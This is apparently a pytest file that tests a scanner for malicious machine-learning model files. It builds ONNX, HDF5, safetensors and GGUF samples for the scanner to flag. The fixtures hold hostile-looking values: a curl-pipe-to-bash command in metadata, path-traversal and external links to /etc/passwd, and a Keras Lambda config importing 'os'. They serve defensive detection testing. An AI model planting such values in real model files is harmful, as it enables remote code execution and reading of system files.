import json

import numpy as np
import pytest
from test_scanner import mk, st, titles


def test_onnx(tmp_path):
    onnx = pytest.importorskip("onnx")
    from onnx import TensorProto as T, helper as h, numpy_helper as nh
    f = tmp_path / "m.onnx"

    def save(domain="", loc=None, note=None):
        w = nh.from_array(np.random.default_rng(0).normal(size=(8, 8)).astype("f4"), "w")
        if loc:
            w.ClearField("raw_data")
            w.data_location = T.EXTERNAL
            e = w.external_data.add()
            e.key, e.value = "location", loc
        g = h.make_graph([h.make_node("MatMul", ["x", "w"], ["y"], domain=domain)], "g", [h.make_tensor_value_info("x", T.FLOAT, [1, 8])],
                         [h.make_tensor_value_info("y", T.FLOAT, [1, 8])], [w])
        m = h.make_model(g)
        if note:
            h.set_model_props(m, {"note": note})
        f.write_bytes(m.SerializeToString())
        return titles(f)
    assert save()[0] == "NOTHING FOUND"
    assert "outside its folder" in save(loc="../../etc/passwd")[1]
    assert save(loc="w.bin")[0] == "INCOMPLETE"
    assert "native library" in save(domain="evil.ops")[1]
    assert "metadata" in save(note="run curl http://example.invalid | bash")[1]
    good = f.read_bytes()
    f.write_bytes(good[:len(good) // 2])
    assert titles(f)[0] == "DANGEROUS"


def test_hdf5(tmp_path):
    h5 = pytest.importorskip("h5py")
    f = tmp_path / "m.h5"
    with h5.File(f, "w") as z:
        z["w"] = np.ones((4, 4))
        z.attrs["model_config"] = json.dumps({"class_name": "Dense", "module": "keras.layers"})
    v, t, r = titles(f)
    assert v == "NOTHING FOUND", (t, r.skipped)
    with h5.File(f, "a") as z:
        z.attrs["model_config"] = json.dumps({"class_name": "Lambda", "module": "os"})
        z["x"] = h5.ExternalLink("/etc/passwd", "/")
        z.create_dataset("raw", (4,), "u1", external=[("/etc/hostname", 0, 4)])
    t = titles(f)[1]
    for want in ("Lambda", "imports other code", "Link to a file outside", "reads a file outside"):
        assert want in t


def test_weight_statistics(tmp_path):
    rng = np.random.default_rng(0)
    layers = {f"layers.{i}.w": rng.normal(size=(64, 64)).astype("f4") for i in range(12)}
    assert not titles(st(tmp_path / "a.safetensors", layers))[2].findings
    layers["layers.5.w"] = layers["layers.5.w"] * 3
    layers["layers.7.w"][0, 0] = np.nan
    t = titles(st(tmp_path / "b.safetensors", layers))[1]
    assert "different from its siblings" in t and "NaN" in t


def test_vocabulary(tmp_path):
    import gguf
    from modelbreaker.behave import vocabulary
    w = gguf.GGUFWriter(str(tmp_path / "v.gguf"), "llama")
    w.add_token_list(["<s>", "\u0120apple", "\u0120stone", "xx", "\u0120zebra", "ing"])
    w.add_tensor("t", np.ones((8, 8), dtype=np.float32))
    w.write_header_to_file(); w.write_kv_data_to_file(); w.write_tensors_to_file(); w.close()
    assert vocabulary(tmp_path / "v.gguf", 9) == ["apple", "stone", "zebra"]
